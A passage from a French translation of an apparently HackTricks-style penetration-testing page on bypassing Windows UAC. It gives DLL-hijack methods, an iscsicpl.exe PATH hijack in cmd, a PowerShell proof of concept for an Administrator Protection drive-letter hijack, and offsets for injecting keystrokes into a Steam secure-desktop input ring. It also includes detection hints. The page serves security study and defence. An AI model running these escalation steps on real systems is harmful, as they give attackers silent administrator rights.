![Faire pointer ms-settings vers une extension personnalisée (.thm) et associer cette extension à notre charge utile - Autre contournement de l’UAC : vous pouvez y parvenir à l’aide d’une session meterpreter. Migrez vers un processus dont la valeur Session...](<../../images/image (863).png>)

(_explorer.exe_ devrait fonctionner)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>Contournement de l’UAC avec interface graphique

Si vous avez accès à une **interface graphique, vous pouvez simplement accepter l’invite de l’UAC** lorsqu’elle apparaît ; vous n’avez pas vraiment besoin d’un contournement technique. Par conséquent, obtenir une session graphique suffit souvent à éviter les obstacles pratiques ajoutés par l’UAC.

De plus, si vous obtenez une session graphique qu’une personne utilisait (éventuellement via RDP), certains **outils s’exécuteront en tant qu’administrateur** et vous permettront d’**exécuter** un **cmd** , par exemple **en tant qu’administrateur** , directement sans que l’UAC vous le demande à nouveau, comme avec [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Cela peut être un peu plus **discret**.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Contournement de l’UAC par force brute bruyante

Si le bruit généré est acceptable, un outil tel que [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) peut demander à plusieurs reprises une élévation jusqu’à ce que l’utilisateur l’accepte.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Votre propre contournement - Méthodologie de base pour contourner l’UAC

Si vous examinez **UACME** , vous constaterez que **de nombreux contournements de l’UAC exploitent le détournement de DLL** (souvent en faisant charger à un binaire exécuté avec des privilèges élevés une DLL contrôlée par l’attaquant depuis un chemin accessible en écriture). [Lisez ceci pour apprendre à rechercher une vulnérabilité de détournement de DLL](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Trouvez un binaire qui s’**élève automatiquement** (vérifiez qu’il s’exécute avec un niveau d’intégrité élevé).
2. Avec Procmon, repérez les événements « **NAME NOT FOUND** » susceptibles d’être vulnérables au **détournement de DLL**.
3. Vous devrez probablement **écrire** la DLL dans certains **chemins protégés** (comme C:\Windows\System32), où vous ne disposez pas des droits d’écriture. Vous pouvez contourner cela en utilisant :
   1. **wusa.exe** : Windows 7, 8 et 8.1. Cet outil permet d’extraire le contenu d’un fichier CAB dans des chemins protégés (car il s’exécute avec un niveau d’intégrité élevé).
   2. **IFileOperation** : Windows 10.
4. Préparez un **script** pour copier votre DLL dans le chemin protégé et exécuter le binaire vulnérable qui s’élève automatiquement.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Une autre technique de contournement de l’UAC

Elle consiste à surveiller si un **binaire à élévation automatique** tente de **lire** dans le **registre** le **nom/chemin** d’un **binaire** ou d’une **commande** à **exécuter** (c’est d’autant plus intéressant si le binaire recherche ces informations dans **HKCU**).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>Contournement de l’UAC via `SysWOW64\iscsicpl.exe` + détournement de DLL du `PATH` utilisateur

Le binaire 32 bits `C:\Windows\SysWOW64\iscsicpl.exe` est un binaire **à élévation automatique** qui peut être détourné pour charger `iscsiexe.dll` en fonction de l’ordre de recherche. Si vous pouvez placer un fichier `iscsiexe.dll` malveillant dans un dossier **accessible en écriture par l’utilisateur** , puis modifier le `PATH` de l’utilisateur actuel (par exemple via `HKCU\Environment\Path`) afin que ce dossier soit parcouru, Windows peut charger la DLL de l’attaquant dans le processus `iscsicpl.exe` exécuté avec des privilèges élevés, **sans afficher d’invite UAC**.<sup>[[1]](#references)[[6]](#references)</sup>

Remarques pratiques :
- Cela est utile lorsque l’utilisateur actuel appartient au groupe **Administrateurs** , mais s’exécute avec un **niveau d’intégrité moyen** en raison de l’UAC.
- La copie **SysWOW64** est celle qui est pertinente pour ce contournement. Traitez la copie **System32** comme un binaire distinct et validez son comportement séparément.
- Cette technique combine l’**élévation automatique** et le **détournement de l’ordre de recherche des DLL** ; le même processus ProcMon utilisé pour les autres contournements de l’UAC permet donc de vérifier le chargement de la DLL manquante.

Déroulement minimal :

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Pistes de détection :
- Déclenchez une alerte en cas de `reg add` ou d’écriture dans le Registre vers `HKCU\Environment\Path`, immédiatement suivie de l’exécution de `C:\Windows\SysWOW64\iscsicpl.exe`.
- Recherchez `iscsiexe.dll` dans des emplacements **contrôlés par l’utilisateur** , tels que `%TEMP%` ou `%LOCALAPPDATA%\Microsoft\WindowsApps`.
- Corrélez les lancements de `iscsicpl.exe` avec des processus enfants inattendus ou le chargement de DLL depuis des répertoires ne faisant pas partie des répertoires Windows habituels.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Recherches plus récentes à examiner séparément

Certaines chaînes d’attaque découvertes après 2024 ne ressemblent plus aux détournements classiques du Registre `HKCU\Software\Classes`. Par exemple, l’empoisonnement du cache de contexte d’activation peut combiner un **remappage de lecteur** et une **redirection de DLL** pour passer d’un niveau d’intégrité moyen à élevé en utilisant des interfaces utilisateur de confiance ou des binaires à élévation automatique comme `ctfmon.exe`, puis des cibles telles que `fodhelper.exe`. Au lieu de reproduire ici le PoC volumineux, consultez les exemples de charges utiles concis dans :

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Protection de l’administrateur (version préliminaire) : détournement de lettre de lecteur via la table des périphériques DOS propre à chaque session d’ouverture de session

> [!NOTE]
> En août 2026, Microsoft présente toujours la protection de l’administrateur comme une **version préliminaire Insider** : le déploiement d’octobre 2025 a été annulé et est prévu à une date ultérieure. Avant de tester ces chaînes, vérifiez que le **mode d’approbation de l’administrateur avec protection de l’administrateur** est bien activé et que l’appareil a été redémarré ; la seule présence d’une chaîne de version standard 25H2 ne prouve pas que la fonctionnalité est active.<sup>[[10]](#references)</sup>

Pour connaître toute la surface d’attaque de `RAiLaunchAdminProcess` / UIAccess sur les versions préliminaires de Windows 11 25H2, consultez la page dédiée :

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

La « protection de l’administrateur » de Windows 11 25H2 utilise des jetons d’administrateur fantôme avec des tables `\Sessions\0\DosDevices/<LUID>` propres à chaque session. Le répertoire est créé à la demande par `SeGetTokenDeviceMap` lors de la première résolution de `\??`. Si l’attaquant usurpe le jeton d’administrateur fantôme au niveau **SecurityIdentification** uniquement, le répertoire est créé avec l’attaquant comme **propriétaire** (il hérite de `CREATOR OWNER`), ce qui permet de créer des liens de lettre de lecteur prioritaires sur `\GLOBAL??`.<sup>[[7]](#references)</sup>

**Étapes :**

1. Depuis une session à faibles privilèges, appelez `RAiProcessRunOnce` pour lancer un `runonce.exe` d’administrateur fantôme sans invite.
2. Dupliquez son jeton principal en un jeton d’**identification** , puis usurpez-le lors de l’ouverture de `\??` afin de forcer la création de `\Sessions\0\DosDevices/<LUID>` sous le contrôle de l’attaquant.
3. Créez-y un lien symbolique `C:` pointant vers un emplacement de stockage contrôlé par l’attaquant ; les accès ultérieurs au système de fichiers dans cette session résoudront `C:` vers le chemin de l’attaquant, permettant le détournement de DLL ou de fichiers sans invite.

**PoC PowerShell (NtObjectManager) :**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

Sur les hôtes en préversion, la protection de l’administrateur consigne les approbations et les échecs sous forme d’événements ETW **15031** et **15032** auprès du fournisseur `Microsoft-Windows-LUA`. Les événements incluent le SID du demandeur, le chemin de l’application, le résultat, le compte administrateur géré et la méthode d’authentification : les tentatives d’exploitation répétées ou les échecs de manipulation de l’interface ne passent donc pas inaperçus.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Entrées du bureau sécurisé transmises par un anneau de mémoire partagée accessible en écriture

Un composant auxiliaire du bureau sécurisé peut compromettre l’invite UAC si un utilisateur à intégrité moyenne peut écrire dans son IPC d’entrée. Dans la conception Steam décrite, `IClientSecureDesktop::BStartStreaming` lance `secure_desktop_capture.exe` en tant que SYSTEM sur `winsta0\winlogon`. Il expose `Global\SecureDesktopInput_mem-IPCWrapper` avec un accès utilisateur `GENERIC_ALL` ; le composant auxiliaire consomme les entrées de l’anneau et appelle `SendInput` sur le bureau sécurisé. Cela diffère d’UIAccess ou de la modification de `PromptOnSecureDesktop` : l’entrée est transmise par un processus qui s’exécute déjà sur ce bureau. Consultez le [démarrage de l’IPC du service](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc) pour savoir comment le client accède à ce gestionnaire. <sup>[[15]](#references)[[16]](#references)</sup>

L’anneau comporte 128 emplacements de 173 octets. Ses compteurs d’écriture et de lecture se trouvent à `0x414` et `0x418`, l’emplacement `N` étant à `0x41c + 173*N`. Définissez le premier octet de l’emplacement sur `0` pour indiquer du texte en clair, copiez immédiatement après une structure Windows `INPUT` de 40 octets, puis incrémentez le compteur d’écriture. Pour un administrateur à intégrité moyenne confronté à une invite de consentement, une pression puis un relâchement de la touche `Y` peuvent activer le bouton de validation de l’UAC après le lancement d’un exécutable qui demande une élévation ; cela ne permet pas de répondre à une invite d’identifiants d’utilisateur standard. **Le contrôle du consentement reste essentiel** : le composant auxiliaire ne transmet les entrées qu’après que l’utilisateur a approuvé son invite `InputEnabled` pour la période d’autorisation en cours de 90 jours. Une zone de mémoire mappée lisible et accessible en écriture ne prouve pas à elle seule que l’entrée parvient à l’invite ; comparez le compteur de lecture avant et après un test contrôlé. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [LOLBAS : Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Documentation Microsoft – Fonctionnement du contrôle de compte d’utilisateur](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – Collection de techniques de contournement de l’UAC](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – Outil d’analyse de compatibilité et de lancement pour le contournement de l’UAC](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI adopte l’IA pour générer des portes dérobées PowerShell](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Opération TrueChaos : exploitation d’une vulnérabilité zero-day contre des cibles gouvernementales d’Asie du Sud-Est](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Contournement de la protection de l’administrateur Windows](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – Contourner l’UAC à l’aide de la tâche SilentCleanup](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – Contournements d’UnifiedConsent, TabTip et Narrator avec notifications permanentes](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – Protection de l’administrateur](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – Appeler des serveurs RPC Windows locaux depuis .NET](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte améliore CoolClient avec un rootkit du noyau Windows signé](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT : un cheval de Troie Windows totalement indétectable conçu pour espionner, voler et terroriser](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Actionner la valve](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – Preuves de concept pour Actionner la valve](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [PoC original de contournement de l’UAC avec QuickAssist](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Stratégie BrowserExecutableFolder de Microsoft Edge WebView2](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – Contourner la protection de l’administrateur en exploitant l’accès à l’interface utilisateur](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
